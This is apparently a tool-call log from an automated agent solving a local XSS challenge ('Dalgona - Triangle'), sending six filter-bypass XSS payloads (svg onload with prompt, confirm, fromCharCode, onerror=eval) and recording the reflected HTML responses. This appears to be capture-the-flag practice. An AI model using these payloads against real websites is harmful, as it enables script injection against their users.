# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: bypass_xss_prompt_confirm_no_a
- **Call ID**: 3ETEsQPKbewm0fh4a61SxlAcQkH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=prompt(/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=confirm(/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=prompt(String.fromCharCode(88,83,83))%3E
    /page?name=%22%3E%3Csvg/onload=confirm(String.fromCharCode(88,83,83))%3E
    /page?name=%22%3E%3Csvg/onload=window.onerror=eval;throw/XSS/%3E
    /page?name=%22%3E%3Csvg/onload=location='javascript:prompt('+String.fromCharCode(88,83,83)+')'%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/6] /page?name=%22%3E%3Csvg/onload=confirm(String.fromCharCode(88,83,83))%3E -> Status: 200, Size: 1051 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=prompt(/XSS/.source)%3E -> Status: 200, Size: 1033 bytes
[info] [3/6] /page?name=%22%3E%3Csvg/onload=prompt(String.fromCharCode(88,83,83))%3E -> Status: 200, Size: 1050 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=confirm(/XSS/.source)%3E -> Status: 200, Size: 1034 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=location='javascript:prompt('+String.fromCharCode(88,83,83)+')'%3E -> Status: 200, Size: 1076 bytes
[info] [5/6] /page?name=%22%3E%3Csvg/onload=window.onerror=eval;throw/XSS/%3E -> Status: 200, Size: 943 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #4: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-534892890.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /page?name=%22%3E%3Csvg/onload=confirm(String.fromCharCode(88,83,83))%3E
Status: 200
Size: 1051 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:26:07 GMT
Content-Length: 1051


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=confirm(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=confirm(String.fromCharCode(88,83,83))>">
  24 |                 </form>
  25 |             </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=prompt(/XSS/.source)%3E
Status: 200
Size: 1033 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:26:07 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=prompt(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=prompt(/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=prompt(/XSS/.source)>">
                                                                                                                   ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload=prompt(String.fromCharCode(88,83,83))%3E
Status: 200
Size: 1050 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:26:10 GMT
Content-Length: 1050


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=prompt(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=prompt(String.fromCharCode(88,83,83))>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=confirm(/XSS/.source)%3E
Status: 200
Size: 1034 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:26:10 GMT
Content-Length: 1034


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=confirm(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=confirm(/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=confirm(/XSS/.source)>">
                                                                                                                    ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=location='javascript:prompt('+String.fromCharCode(88,83,83)+')'%3E
Status: 200
Size: 1076 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:26:10 GMT
Content-Length: 1076


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=location='javascript:prompt(' String.fromCharCode(88,83,83) ')'>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=location='javascript:prompt(' String.fromCharCode(88,83,83) ')'>">
  24 |                 </form>
  25 |             </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=window.onerror=eval;throw/XSS/%3E
Status: 200
Size: 943 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:26:10 GMT
Content-Length: 943


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.onerror=eval;throw/XSS/>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.onerror=eval;throw/XSS/>">
                                                                                                                                     ^~~~  
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /page?name=%22%3E%3Csvg/onload=confirm(String...   200      1051      
[info] 1      /page?name=%22%3E%3Csvg/onload=prompt(/XSS/.s...   200      1033      
[info] 3      /page?name=%22%3E%3Csvg/onload=prompt(String....   200      1050      
[info] 2      /page?name=%22%3E%3Csvg/onload=confirm(/XSS/....   200      1034      
[info] 6      /page?name=%22%3E%3Csvg/onload=location='java...   200      1076      
[info] 5      /page?name=%22%3E%3Csvg/onload=window.onerror...   200      943       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
